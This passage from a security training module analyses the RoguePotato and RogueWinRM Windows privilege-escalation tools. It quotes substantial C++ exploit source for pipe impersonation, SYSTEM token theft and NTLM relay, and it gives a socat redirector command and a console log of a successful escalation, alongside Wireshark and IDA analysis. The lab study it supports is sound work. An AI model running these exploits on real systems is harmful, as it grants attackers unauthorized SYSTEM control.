The `PipeServer` routine (`PipeServer.cpp`) creates a named pipe using [`CreateNamedPipe`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea) and waits for a client connection via [`ConnectNamedPipe`](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-connectnamedpipe). Once a connection is established, it impersonates the client using [`ImpersonateNamedPipeClient`](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient) and invokes `ExecuteSystem`.

```cpp
DWORD WINAPI PipeServer(LPVOID lpParam)
{
// <SNIP>

	hPipe = CreateNamedPipe(
		PipeName,
		PIPE_ACCESS_DUPLEX,
		PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT,
		PIPE_UNLIMITED_INSTANCES,
		sizeof(DWORD),
		0,
		NMPWAIT_USE_DEFAULT_WAIT,
		&sa);

	if (hPipe == INVALID_HANDLE_VALUE) {


		printf("[-] Error CreatePipe %d", GetLastError());
		return 0;
	}

	printf("[*] Listening on pipe %S, waiting for client to connect\n", PipeName);
	isConnected = ConnectNamedPipe(hPipe, NULL) ? TRUE : (GetLastError() == ERROR_PIPE_CONNECTED);
	if (isConnected)
	{
		printf("[*] Client connected!\n");
		ReadFile(hPipe, buffer, sizeof(buffer) - 1, &dwRead, NULL);
		if (!ImpersonateNamedPipeClient(hPipe)) {
			printf("[-] Failed to impersonate the client.%d %d\n", GetLastError(), dwRead);
			return 0;
		}
		OpenThreadToken(GetCurrentThread(), MAXIMUM_ALLOWED, TRUE, &hToken);
		if(ExecuteSystem(commandline, hToken))
			wprintf(L"[+] RoguePotato gave you the SYSTEM powerz :D\n");
		else
			wprintf(L"[-] RoguePotato something went wrong :-(\n");

	}

// <SNIP>
```



Since RPCSS runs under the `NT AUTHORITY\NETWORK SERVICE` account, RoguePotato initially impersonates this identity. While this token does not directly provide SYSTEM privileges, <u>it allows access to the RPCSS process and its token handles</u>:

![Process Hacker “svchost.exe (792) Properties” on the Handles tab showing many Token handles, including multiple impersonation tokens for NT AUTHORITY\SYSTEM, LOCAL SERVICE, NETWORK SERVICE, and SRV-2\Administrator, with granted access (e.g., Read or Full control).](images/module-334-092.png)<br>

The [`ExecuteSystem`](https://github.com/antonioCoco/RoguePotato/blob/master/RoguePotato/TokenKidnapping.cpp#L112) function retrieves the RPCSS process identifier, opens the process, enumerates all handles, and duplicates them to locate token handles.

```cpp
int ExecuteSystem(wchar_t *command, HANDLE hThreadToken)
{
// <SNIP>

	pid=GetServicePid((wchar_t *)L"rpcss");
	if (!(processHandle = OpenProcess(MAXIMUM_ALLOWED, FALSE, pid)))
	{
		printf("[-] Could not open PID %d!)\n", pid);
		return 0;
	}

	handleInfo = (PSYSTEM_HANDLE_INFORMATION)malloc(handleInfoSize);
     while ((status = NtQuerySystemInformation(
		SystemHandleInformation,
		handleInfo,
		handleInfoSize,
		NULL
	)) == STATUS_INFO_LENGTH_MISMATCH)
		handleInfo = (PSYSTEM_HANDLE_INFORMATION)realloc(handleInfo, handleInfoSize *= 2);
	if (!NT_SUCCESS(status))
	{
		printf("NtQuerySystemInformation failed!\n");
		return 0;
	}

	for (i = 0; i < handleInfo->HandleCount; i++)
	{
		SYSTEM_HANDLE handle = handleInfo->Handles[i];

		
		if (handle.ProcessId != pid)
			continue;

		if (DuplicateHandle(processHandle, (HANDLE)handle.Handle,
			GetCurrentProcess(), &dupHandle,
			MAXIMUM_ALLOWED, FALSE, 0x02) == FALSE)
		{
			//printf("[-] Error Dup Handle!%d\n", GetLastError());
		
			continue;
		}

// <SNIP>
```



For each discovered token handle, `ExecuteSystem` checks whether it corresponds to a SYSTEM token. When found, it impersonates the token using `ImpersonateLoggedOnUser`, duplicates both primary and impersonation tokens, and uses `CreateProcessAsUserW` or `CreateProcessWithTokenW` to spawn the target executable with SYSTEM privileges.

```cpp
// <SNIP>

		objectTypeInfo = (POBJECT_TYPE_INFORMATION)malloc(0x1000);
		if (!NT_SUCCESS(NtQueryObject(
			dupHandle,
			ObjectTypeInformation,
			objectTypeInfo,
			0x1000,
			NULL
		)))
		{
			//printf("[-] Error NtQueryObject %d!\n",GetLastError());
			
			CloseHandle(dupHandle);
			continue;
		}

		if (!wcsncmp(objectTypeInfo->Name.Buffer, L"Token", objectTypeInfo->Name.Length / 2))
		{
			if (IsTokenSystem((HANDLE)dupHandle) && ImpersonateLoggedOnUser(dupHandle) != 0)
			{
				printf("[+] Got SYSTEM Token!!!\n", GetLastError());
				if (!DuplicateTokenEx(dupHandle, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &pToken1))
				{
					printf("[-] Error duplicating Primary Token:%d\n", GetLastError());
					break;

				}
				if (!DuplicateTokenEx(dupHandle, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenImpersonation, &pToken2))
				{
					printf("[-] Error duplicating ImpersonationToken:%d\n", GetLastError());
					break;

				}
				

				HasAssignPriv = EnablePriv(pToken1, SE_ASSIGNPRIMARYTOKEN_NAME);

				if (HasAssignPriv)
				{

					printf("[*] Token has SE_ASSIGN_PRIMARY_NAME, using CreateProcessAsUser() for launching: %S\n", command);
					//GetTokenInformation(hThreadToken, TokenSessionId, &sessionid, sizeof(sessionid), &Size);
					//SetTokenInformation(pToken1, TokenSessionId, &sessionid, sizeof(sessionid));
                  	b1 = CreateProcessAsUserW(
							pToken1,            // client's access token
							NULL,              // file to execute
							command,     // command line
							NULL,              // pointer to process SECURITY_ATTRIBUTES
							NULL,              // pointer to thread SECURITY_ATTRIBUTES
							FALSE,             // handles are not inheritable
							CREATE_NEW_CONSOLE,   // creation flags
							NULL,              // pointer to new environment block
							NULL,              // name of current directory
							&si,               // pointer to STARTUPINFO structure
							&pi                // receives information about new process
						);

// <SNIP>
```

In summary, RoguePotato performs the following sequence of actions:

1. Uses `TriggerDCOM` to force `CoGetInstanceFromIStorage` to create a privileged BITS COM server.
2. The Service Control Manager activates the COM server.
3. The privileged COM server unmarshals the crafted `OBJREF` and issues an OXID resolution request.
4. The local RPCSS service handles the request and connects to the rogue OXID Resolver.
5. The rogue OXID Resolver responds with the binding string `ncacn_np:localhost/pipe/roguepotato[\pipe\epmapper]`.
6. RPCSS connects to the fake epmapper named pipe as `NT AUTHORITY\NETWORK SERVICE`.
7. RoguePotato impersonates Network Service and enumerates RPCSS token handles.
8. A SYSTEM token is duplicated and used to spawn a process running as SYSTEM.

The following diagram shows the sequence of operations that occur during a `RoguePotato` LPE attack:

![Diagram of RoguePotato flow: RoguePotato hosts a named‑pipe server (\\.\pipe\roguepotato\pipe\epmapper), calls CoGetInstanceFromIStorage to SCM, which activates BITS COM Server; RPCSS/IOXIDResolver (135) resolves the IStorage OXID via a rogue OXID resolver (TCP/135) and then connects to the named pipe as Network Service, allowing RoguePotato to enumerate tokens and duplicate a SYSTEM token.](images/module-334-093.png)<br>

---
## RoguePotato Analysis with Wireshark

When executing [RoguePotato](https://github.com/antonioCoco/RoguePotato/tree/master) while monitoring network traffic with Wireshark, the rogue OXID Resolver runs locally on the target system. Incoming RPC traffic destined for TCP port `135` is intercepted and transparently forwarded to an external redirector, which then relays it back to the local rogue OXID Resolver listening on TCP port `9999`.

The following `socat` command creates this redirection by binding locally to TCP port `135` and forwarding all incoming connections to `192.168.127.132:9999`, allowing RoguePotato to receive and handle DCOM activation requests as if they were processed by a legitimate OXID Resolver:

```shell
sudo socat tcp-listen:135,reuseaddr,fork tcp:192.168.127.132:9999
```

To validate the exploit, we can first launch a command prompt in the security context of a service account using `PsExec64.exe`.

```shell
C:\Users\Public\Executables>C:\Users\Public\PSTools\PsExec64.exe -i -u "nt authority\local service" cmd.exe
```

From this context, `RoguePotato.exe` is executed to trigger the DCOM activation and token impersonation process:

```shell
C:\Users\Public\Executables>whoami
nt authority\local service

C:\Users\Public\Executables>RoguePotato.exe -r 10.129.201.127 -e "C:\Windows\system32\cmd․exe" -l 9999
[+] Starting RoguePotato...
[*] Creating Rogue OXID resolver thread
[*] Creating Pipe Server thread..
[*] Creating TriggerDCOM thread...
[*] Listening on pipe \\.\pipe\RoguePotato\pipe\epmapper, waiting for client to connect
[*] Starting RogueOxidResolver RPC Server listening on port 9999 ...
[*] Calling CoGetInstanceFromIStorage with CLSID:{4991d34b-80a1-4291-83b6-3328366b9097}
[*] IStoragetrigger written:110 bytes
[*] SecurityCallback RPC call
[*] ResolveOxid2 RPC call, this is for us!
[*] ResolveOxid2: returned endpoint binding information = ncacn_np:localhost/pipe/RoguePotato[\pipe\epmapper]
[*] Client connected!
[+] Got SYSTEM Token!!!
[*] Token has SE_ASSIGN_PRIMARY_NAME, using CreateProcessAsUser() for launching: C:\Windows\system32\cmd․exe
[+] RoguePotato gave you the SYSTEM powerz :D
```

During external traffic capture (`roguepotato_eth.pcapng`), the following sequence is observed:

1. The target sends `ServerAlive2` to the redirector, which forwards it to port 9999.
2. RPCSS attempts an NTLMSSP bind, fails due to redirection, and falls back to ANONYMOUS authentication.
3. RPCSS sends a `ResolveOxid2` request through the redirector.

![Wireshark packet list highlighting three phases of DCE/RPC IOXIDResolver traffic between 192.168.127.130 and 192.168.127.132: (1) ServerAlive2 with “Malformed Packet” responses, (2) RPC bind with NTLMSSP negotiate/challenge/auth followed by a ResolveOxid2 request that returns access denied, and (3) subsequent ResolveOxid2 requests with responses S_OK.](images/module-334-097.png)<br>

The rogue OXID Resolver responds with a string binding that points to the malicious epmapper named pipe.

![Wireshark DCOM IOXIDResolver ResolveOxid2 details showing OxidBindings with NetworkAddr="localhost/pipe/RoguePotato\pipe\epmapper" and SecurityBinding principal NT AUTHORITY\NETWORK SERVICE; HResult: S_OK (0x00000000).](images/module-334-096.png)<br>

On the local system (`roguepotato_localhost.pcapng`), SMB authentication and a connection to the rogue epmapper named pipe can be observed.

![Wireshark packet list of SMB2 loopback traffic showing NTLM session setup, tree connect to \\localhost\IPC$, then create/open of named pipe RoguePotato\pipe\epmapper and DCE/RPC IOXIDResolver bind, ending with STATUS_PIPE_BROKEN.](images/module-334-095.png)<br>

RPCSS then attempts to bind to the `IOXIDResolver` interface over SMB, triggering named pipe impersonation. RoguePotato impersonates Network Service and successfully steals a SYSTEM token.

![Wireshark packet details showing an SMB2 Write Request (0x09) to the named pipe RoguePotato\pipe\epmapper (loopback ::1 to port 445), with write length 116 and file handle information highlighted.](images/module-334-094.png)<br>


# RogueWinRM
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Here, we will need the <code>ACADEMY-PETA-WINSRV25</code> machine. Please navigate to the bottom of the "<code>CVE-2020-12446 LPE Kernel Exploit Analysis</code>" section and click on <code>Click here to spawn the target system!</code>. Then, establish an RDP session to the target IP using the provided credentials. Most of the actions and commands covered from this point until the end of this section can be reproduced directly on the target system, providing a clearer and more practical understanding of the concepts discussed.
</p>
    </div>
</div>

<u>Within the test virtual machine, the compiled sample binary and related tools are located at the following paths:</u>

* **qmgr.dll (Copy)**: `C:\Users\Administrator\Desktop\DLLs\qmgr.dll`
* **qmgr.dll.i64**: `C:\Users\Administrator\Desktop\DLLs\qmgr.dll.i64`
* **PsExec64.exe**: `C:\Users\Public\PSTools\PsExec64.exe`
* **RogueWinRM.exe**: `C:\Users\Public\Executables\RogueWinRM.exe`
---

Rotten Potato and Juicy Potato exploitation techniques commonly abuse the privileged [Background Intelligent Transfer Service (BITS) service](https://learn.microsoft.com/en-us/windows/win32/bits/background-intelligent-transfer-service-portal) to unmarshal a manually crafted `OBJREF` structure and establish relayable RPC authentication. However, this is not the only way the BITS service can be leveraged to trigger privileged authentication.

The BITS service runs under the Network Service account within `svchost.exe -k netsvcs -p`, and its service DLL is located at `%SystemRoot%\System32\qmgr.dll`.

![Registry Editor at HKLM\SYSTEM\ControlSet001\Services\BITS\Parameters showing ServiceDll set to %SystemRoot%\System32\qmgr.dll (and ServiceDllUnloadOnStop = 1).](images/module-334-098.png)<br>

Loading `qmgr.dll` into IDA and navigating to the service entry point shows that the BITS service main routine is implemented as `BITSServiceMain`.

```cpp
void __fastcall ServiceMain(unsigned int a1, unsigned __int16 **a2)
{
  BITSServiceMain(a1, a2, RegisterServiceCtrlHandlerExW);
}
```

`BITSServiceMain` acts as a thin wrapper around the `BITSServiceMainProc` function.

```cpp
void __fastcall BITSServiceMain(
        __int64 a1,
        unsigned __int16 **a2,
        struct SERVICE_STATUS_HANDLE__ *(*a3)(const unsigned __int16 *, unsigned int (*)(unsigned int, unsigned int, void *, void *), void *))
{
  BITSServiceMainProc(a1, a2, a3);
}
```

`BITSServiceMainProc` is responsible for service initialization, component setup, and handling service control requests. It also initializes the queue manager at line 292 via `InitQmgr()`.

```cpp
void __fastcall BITSServiceMainProc(
        __int64 a1,
        unsigned __int16 **a2,
        struct SERVICE_STATUS_HANDLE__ *(*a3)(const unsigned __int16 *, unsigned int (*)(unsigned int, unsigned int, void *, void *), void *))
{

// <SNIP>

 if ( WPP_GLOBAL_Control != (EVENT_LOG *)&WPP_GLOBAL_Control && (*((_BYTE *)WPP_GLOBAL_Control + 28) & 1) != 0 )
    WPP_SF_(*((_QWORD *)WPP_GLOBAL_Control + 2), 38, &WPP_533829f6437c324cb0547291f5f8d64b_Traceguids);
  inited = InitQmgr();
  if ( inited < 0 )
  {
    ComError::ComError((ComError *)v71, inited, 0x2E5u);
    CxxThrowException_0(v71, (_ThrowInfo *)&TI2_AVComError__);
  }

// <SNIP>
```

The queue manager is responsible for managing BITS jobs. The `InitQmgr` routine initializes the job manager on a background thread and invokes `CJobManager::Startup` at offset `InitQmgr+0x1ec` (line 186 of the function's body).

```cpp
__int64 __fastcall InitQmgr()
{
// <SNIP>

 if ( WPP_GLOBAL_Control != (EVENT_LOG *)&WPP_GLOBAL_Control && (*((_BYTE *)WPP_GLOBAL_Control + 28) & 1) != 0 )
      WPP_SF_dq(*((_QWORD *)WPP_GLOBAL_Control + 2), 11, &WPP_c498d5ab4a7433a4c2120cf2f704da8b_Traceguids, v0, v15);
    CJobManager::Startup(v16);
// <SNIP>
```

The `CJobManager::Startup` method first unserializes the database state, then calls the `LazyGlobal<NotificationRegistrar>::Get()` method at line 87.

```cpp
void __fastcall CJobManager::Startup(CJobManager *this)
{
// <SNIP>

    ReportServiceStartupPhase(7);
    CJobManager::UnserializeAndMigrateLegacyState(v1);
    CJobManager::UnserializeDatabaseState(v1);
    v5 = (_QWORD *)LazyGlobal<NotificationRegistrar>::Get();
    v26 = v5;
    *(_QWORD *)&v28 = CJobManager::OnBackgroundAccessChange;

// <SNIP>
```

`LazyGlobal<NotificationRegistrar>::Get()` initializes the global notification registrar using `InitOnceExecuteOnce` and the `LazyGlobal<NotificationRegistrar>::LazyGlobalInitializer` callback:

```cpp
LPVOID LazyGlobal<NotificationRegistrar>::Get()
{
  LPVOID Context; // [rsp+20h] [rbp-88h] BYREF
  void **pExceptionObject; // [rsp+30h] [rbp-78h] BYREF
  __int128 v3; // [rsp+38h] [rbp-70h]
  int v4; // [rsp+48h] [rbp-60h]
  int v5; // [rsp+4Ch] [rbp-5Ch]
  int v6; // [rsp+50h] [rbp-58h]

  Context = 0;
  if ( !InitOnceExecuteOnce(
          &g_GlobalNotificationRegistrar,
          (PINIT_ONCE_FN)LazyGlobal<NotificationRegistrar>::LazyGlobalInitializer,
          0,
          &Context) )
  {
    v4 = -2147024882;
    v5 = 51;
    pExceptionObject = &ComError::`vftable';
    v6 = 1;
    v3 = 0;
    CxxThrowException_0(&pExceptionObject, (_ThrowInfo *)&TI2_AVComError__);
  }
  return Context;
}
```

`LazyGlobal<NotificationRegistrar>::LazyGlobalInitializer` invokes the `CreateSystemEventToNotifierMapping` function.

```cpp
__int64 __fastcall LazyGlobal<NotificationRegistrar>::LazyGlobalInitializer(
        PINIT_ONCE InitOnce,
        PVOID Parameter,
        PVOID *Context)
{
  _BYTE *v4; // rax
  _QWORD *v5; // rbx

  v4 = operator new(0x30u);
  v5 = v4;
  if ( v4 )
  {
    *v4 = 0;
    CreateSystemEventToNotifierMapping((auto_HKEY *)(v4 + 8));
    v5[3] = 0;
    v5[4] = 0;
    v5[5] = 0;
  }
  *Context = v5;
  return 1;
}
```

The most relevant behavior within `CreateSystemEventToNotifierMapping` is the execution of `LazyGlobal<WinRMConfigInfo>::LazyGlobalInitializer` using `InitOnceExecuteOnce` at line 2706:

```cpp
unsigned __int64 __fastcall CreateSystemEventToNotifierMapping(HKEY a1)
{
// <SNIP>

LABEL_624:
  v268[5] = v260;
  Context = 0;
  if ( !InitOnceExecuteOnce(&g_GlobalWinRMConfigInfo, LazyGlobal<WinRMConfigInfo>::LazyGlobalInitializer, 0, &Context) )
  {
    ComError::ComError((ComError *)v574, -2147024882, 0x33u);
    CxxThrowException_0(v574, (_ThrowInfo *)&TI2_AVComError__);
  }

// <SNIP>
}
```

The `LazyGlobal<WinRMConfigInfo>::LazyGlobalInitializer` callback calls `WinRMConfigInfo::IsRemotePowerShellEnabled` at line 10:

```cpp
__int64 __fastcall LazyGlobal<WinRMConfigInfo>::LazyGlobalInitializer(
        PINIT_ONCE InitOnce,
        PVOID Parameter,
        PVOID *Context)
{
  _BYTE *v4; // rbx

  v4 = operator new(1u);
  if ( v4 )
    *v4 = WinRMConfigInfo::IsRemotePowerShellEnabled();
  *Context = v4;
  return 1;
}
```

`WinRMConfigInfo::IsRemotePowerShellEnabled` calls [`CoCreateInstance`](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance) to instantiate a [WSMan object](https://learn.microsoft.com/en-us/windows/win32/winrm/wsman), uses the `IWSMan` interface to create a session, and invokes `IWSManSession::Enumerate` to enumerate configured WinRM listeners at line 83:

```cpp
char __fastcall WinRMConfigInfo::IsRemotePowerShellEnabled()
{
// <SNIP>

  IWSMan = 0;
  Microsoft::WRL::ComPtr<IUnknown>::InternalRelease(&IWSMan);
  v0 = CoCreateInstance(&CLSID_WSMan, 0, 1u, &GUID_190d8637_5cd3_496d_ad24_69636bb5a3b5, &IWSMan);
  if ( v0 < 0 )
  {
    v31 = 0;
    pExceptionObject = &ComError::`vftable';
    v32 = v0;
    v33 = 1331;
    v34 = 1;
    CxxThrowException_0(&pExceptionObject, (_ThrowInfo *)&TI2_AVComError__);
  }
  v24 = 0;
  IDispatch = 0;
  IWSMan2 = IWSMan;
  v2 = *(__int64 (__fastcall **)(LPVOID, const wchar_t *, _QWORD, _QWORD, __int64 (__fastcall ****)(_QWORD, _QWORD, _QWORD)))(*(_QWORD *)IWSMan + 56LL);
  Microsoft::WRL::ComPtr<IUnknown>::InternalRelease(&IDispatch);
  v3 = v2(IWSMan2, L"localhost", 0, 0, (__int64 (__fastcall ****)(_QWORD, _QWORD, _QWORD))&IDispatch);// Call to IWSManSession::Enumerate
  if ( v3 < 0 )
  {
    v36 = 0;
    v35 = &ComError::`vftable';
    v37 = v3;
    v38 = 1339;
    v39 = 1;
    CxxThrowException_0(&v35, (_ThrowInfo *)&TI2_AVComError__);
  }

// <SNIP>
```

To enumerate WinRM listeners, BITS authenticates to the WinRM service using the [SPNEGO](https://en.wikipedia.org/wiki/SPNEGO) protocol. SPNEGO, or Simple and Protected GSSAPI Negotiation Mechanism, is designed to negotiate security mechanisms between a client and a server within the GSS-API framework. To initiate the negotiation, the client, in this case BITS, sends a [`negTokenInit`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-spng/217c771b-7754-475a-a0d5-771ab4cac752) token that includes the initial NTLM authentication message [NTLMSSP](https://learn.microsoft.com/en-us/windows/win32/com/ntlmssp).

![Wireshark view of a WinRM HTTP request: POST /wsman to localhost:5985 with Authorization: Negotiate (SPNEGO) carrying an NTLMSSP_NEGOTIATE message; details show workstation DESKTOP-ALFBT6F and domain WORKGROUP.](images/module-334-099.png)<br>

It is possible to relay SPNEGO authentication by implementing a fake WinRM service and submitting the authentication data to [`AcceptSecurityContext`](https://learn.microsoft.com/en-us/windows/win32/api/sspi/nf-sspi-acceptsecuritycontext) in the same way as Juicy Potato. Since BITS runs in the **Local System** security context, a successful authentication relay results in **Local System** level access. This technique only works when the WinRM service is disabled, which is typically not the case on Windows Server systems.

The following [`RogueWinRM`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp) example illustrates this approach, with the core logic implemented in the [`RunRogueWinRM`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L105) function.

```cpp
int RunRogueWinRM(wchar_t* processname, wchar_t* listen_port, wchar_t *processargs, bool debug) {

	LocalNegotiator* negotiator = new LocalNegotiator();
	bool bitsRunning = true;
	bool triggerBitsStatus = false;
	HANDLE hThread = startListenerThread(listen_port, negotiator, debug);
	Sleep(1000);
	do {
		bitsRunning = isBitsRunning();
		if (bitsRunning) 
			Sleep(30000);
	} while (bitsRunning);
	triggerBitsStatus = triggerBits();
	if (!triggerBitsStatus) {
		printf("\nCannot activate BITS object. Exiting...\n");
		exit(-1);
	}
	else
		printf("\nBITS triggered!\n");

// <SNIP>
```

The `RunRogueWinRM` function first creates a listener thread through [`startListenerThread`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L691), which executes `startListener`.

```cpp
HANDLE startListenerThread(wchar_t* listen_port, LocalNegotiator* negotiator, bool debug) {
	HANDLE hThread;
	THREAD_PARAMETERS threads_params = {};
	threads_params.listen_port = listen_port;
	threads_params.negotiator = negotiator;
	threads_params.debug = debug;
	wprintf(L"\nListening for connection on port %s .... \n", listen_port);
	hThread = CreateThread(0, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(startListener), &threads_params, 0, NULL);
	return hThread;
}
```

The `startListener` routine mirrors the Juicy Potato listener logic. It opens a socket on port 5985 and calls [`findBase64Negotiate`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L366) to locate incoming SPNEGO requests.

```cpp
	iResult = recv(ClientSocket, recvbuf, recvbuflen, 0);
	if (iResult <= 0) SocketError(ClientSocket);
	printf("\nReceived http negotiate request\n");
	if (debug) {
		printf("\nHexdump of received packet:\n");
		hexDump2(NULL, recvbuf, iResult);
	}
	//parsing the base64 of SPNEGO request
	findBase64Negotiate(recvbuf, iResult, base64_spnego_token, &base64spnego_token_len);
	//decoding the base64 of SPNEGO NegTokenInit
	spnego_NegTokenInit_request = base64_decode((const char*)base64_spnego_token, base64spnego_token_len, &spnego_NegTokenInit_request_len);
	//parsing the ntlmssp from the SPNEGO NegTokenInit token
	spnegoResult = parseNegToken(spnego_NegTokenInit_request, spnego_NegTokenInit_request_len, &ntlmssp_request, (unsigned long*)&ntlmssp_request_len);
	if (!spnegoResult) {
		shutdown(ClientSocket, SD_SEND);
		WSACleanup();
		exit(-1);
	}
```


[`findBase64Negotiate`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L470) extracts the value of the `Negotiate` HTTP header.

```cpp
int findBase64Negotiate(char* buffer, int buffer_len, byte* outbuffer, int* outbuffer_len) {
	char pattern_head[10] = { 'N', 'e', 'g', 'o', 't', 'i', 'a', 't', 'e', ' ' };
	char pattern_tail[2] = { 0x0D, 0x0A }; // \r\n
	int index_start = 0;
	for (int i = 0; i < buffer_len; i++) {
	}
	for (int i = 0; i < buffer_len; i++) {
		if (buffer[i] == pattern_head[index_start]) {
			index_start = index_start + 1;
			if (index_start == sizeof(pattern_head)) {
				index_start = i + 1;
				break;
			}
		}
	}
	*outbuffer_len = 0;
	for (int i = index_start; i < buffer_len; i++) {
		if (buffer[i] == pattern_tail[0] && buffer[i + 1] == pattern_tail[1]) {
			break;
		}
		outbuffer[(*outbuffer_len)] = buffer[i];
		*outbuffer_len = (*outbuffer_len) + 1;
	}
	//printf("*outbuffer_len: %d and index_start: %d", *outbuffer_len,index_start);
	//hexDump2(NULL, outbuffer, *outbuffer_len);
	return 0;
}
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The <strong>RogueWinRM</strong> technique works reliably only when the target system is in a workgroup and not joined to an Active Directory domain. On a domain-joined system, whether it is a workstation, a member server, or a domain controller, <strong>SPNEGO</strong> (Negotiate authentication) strongly prefers <strong>Kerberos</strong> over <strong>NTLM</strong>, including for loopback connections to <code>localhost</code> or <code>127.0.0.1</code>. This behavior occurs because Windows can usually obtain a valid Kerberos ticket for the local machine account, which causes SPNEGO to select Kerberos even if WinRM is explicitly configured to disable it. As a result, RogueWinRM receives a Kerberos token that it cannot parse, leading to the <code>Cannot parse SPNEGO NegTokenInit token</code> error and preventing the attack from succeeding. In a non-domain workgroup environment, Kerberos is not available, so SPNEGO falls back to NTLM, allowing the technique to execute as intended. This is why the tool is tested on the <code>ACADEMY-PETA-WINSRV25</code> machine, which is not joined to any domain, unlike <code>ACADEMY-PETA-SRVCACC</code>.</p>
    </div>
</div>


`startListener` then decodes the SPNEGO token and extracts the embedded NTLMSSP message at [line 368](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L368):

```cpp
//decoding the base64 of SPNEGO NegTokenInit
	spnego_NegTokenInit_request = base64_decode((const char*)base64_spnego_token, base64spnego_token_len, &spnego_NegTokenInit_request_len);
	//parsing the ntlmssp from the SPNEGO NegTokenInit token
	spnegoResult = parseNegToken(spnego_NegTokenInit_request, spnego_NegTokenInit_request_len, &ntlmssp_request, (unsigned long*)&ntlmssp_request_len);
	if (!spnegoResult) {
		shutdown(ClientSocket, SD_SEND);
		WSACleanup();
		exit(-1);
	}
```

The NTLM data is processed by calling [`processNtlmBytes`](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L377), following the same approach used by Juicy Potato.

```cpp
	//calling AcceptSecurityContext() on the challenge request
	processNtlmBytes((char*)ntlmssp_request, ntlmssp_request_len, negotiator);
	ntlmssp_type2 = negotiator->returnType2(&ntlmssp_type2_len);
```

NTLM Type 1 messages are handled by calling `AcquireCredentialsHandle` and `AcceptSecurityContext` to initiate the authentication exchange.

```cpp
int LocalNegotiator::handleType1(char* ntlmBytes, int len)
{
	//printf("\n--handleType1 start --\n");
	TCHAR lpPackageName[1024] = L"Negotiate";
	TimeStamp ptsExpiry;

	int status = AcquireCredentialsHandle(
		NULL,
		lpPackageName,
		SECPKG_CRED_INBOUND,
		NULL,
		NULL,
		0,
		NULL,
		&hCred,
		&ptsExpiry);

	if (status != SEC_E_OK)
	{
		printf("Error in AquireCredentialsHandle");
		return -1;
	}

	InitTokenContextBuffer(&secClientBufferDesc, &secClientBuffer);
	InitTokenContextBuffer(&secServerBufferDesc, &secServerBuffer);

	phContext = new CtxtHandle();

	secClientBuffer.cbBuffer = static_cast<unsigned long>(len);
	secClientBuffer.pvBuffer = ntlmBytes;

	ULONG fContextAttr;
	TimeStamp tsContextExpiry;

	status = AcceptSecurityContext(
		&hCred,
		nullptr,
		&secClientBufferDesc,
		ASC_REQ_ALLOCATE_MEMORY | ASC_REQ_CONNECTION,
		//STANDARD_CONTEXT_ATTRIBUTES,
		SECURITY_NATIVE_DREP,
		phContext,
		&secServerBufferDesc,
		&fContextAttr,
		&tsContextExpiry);

	//printf("\n-- Result of AcceptSecurityContext() = status: 0x%x--\n", status);
	//printf("\n--handleType1 end --\n");
	return status;
}
```

`startListener` generates a `negTokenTarg` token containing the NTLM challenge and returns it to the client in an HTTP 401 response.

```cpp
	ntlmssp_type2 = negotiator->returnType2(&ntlmssp_type2_len);
	//forging ntlmssp challenge response
	spnegoResult = genNegTokenTarg((unsigned char *)ntlmssp_type2, ntlmssp_type2_len, (unsigned char **)&ntlmssp_type2_full, (unsigned long*)&ntlmssp_type2_full_len);
	if (!spnegoResult) {
		shutdown(ClientSocket, SD_SEND);
		WSACleanup();
		exit(-1);
	}
	//encoding ntlmssp challenge response
	ntlmssp_type2_b64 = base64_encode((const unsigned char*)ntlmssp_type2_full, (size_t)ntlmssp_type2_full_len, &ntlmssp_type2_b64_len);
	//forging http response packet 401 with type 2 ntlm chellenge response
	http_response_type2_packet_len = sizeof(http_response_type2_head) + ntlmssp_type2_b64_len + sizeof(http_response_type2_tail);
	http_response_type2_packet = (char*)malloc(http_response_type2_packet_len);
	memcpy(http_response_type2_packet, http_response_type2_head, sizeof(http_response_type2_head));
	memcpy((http_response_type2_packet + sizeof(http_response_type2_head) - 1), ntlmssp_type2_b64, ntlmssp_type2_b64_len);
	memcpy((http_response_type2_packet + sizeof(http_response_type2_head) + ntlmssp_type2_b64_len - 1), http_response_type2_tail, sizeof(http_response_type2_tail));
	if (debug) {
		printf("\nHexdump of http_response_type2_packet:\n");
		hexDump2(NULL, http_response_type2_packet, http_response_type2_packet_len);
	}
	printf("\nSending the 401 http response with ntlm type 2 challenge\n");
	iResult = send(ClientSocket, http_response_type2_packet, http_response_type2_packet_len - 2, 0);

```

BITS then sends the NTLM authentication message, which is again processed by `processNtlmBytes` at [line 412](https://github.com/antonioCoco/RogueWinRM/blob/master/RogueWinRM.cpp#L412):

```cpp
	iResult = recv(ClientSocket, recvbuf, 4096, 0);
	if (iResult <= 0) SocketError(ClientSocket);
	printf("\nReceived http packet with ntlm type3 response\n");
	if (debug) {
		printf("\nHexdump of received packet http_request_type3_packet:\n");
		hexDump2(NULL, recvbuf, iResult);
	}
	printf("\nUsing ntlm type3 response in AcceptSecurityContext()\n");
	findBase64Negotiate(recvbuf, iResult, base64_ntlmssp_authorization, &base64_ntlmssp_authorization_len);
	spnego_NegTokenTarg_response = base64_decode((const char*)base64_ntlmssp_authorization, base64_ntlmssp_authorization_len, &spnego_NegTokenTarg_response_len);
	spnegoResult = parseNegToken(spnego_NegTokenTarg_response, spnego_NegTokenTarg_response_len, &ntlmssp_authorization, (unsigned long*)&ntlmssp_authorization_len);
	processNtlmBytes((char*)ntlmssp_authorization, ntlmssp_authorization_len, negotiator);
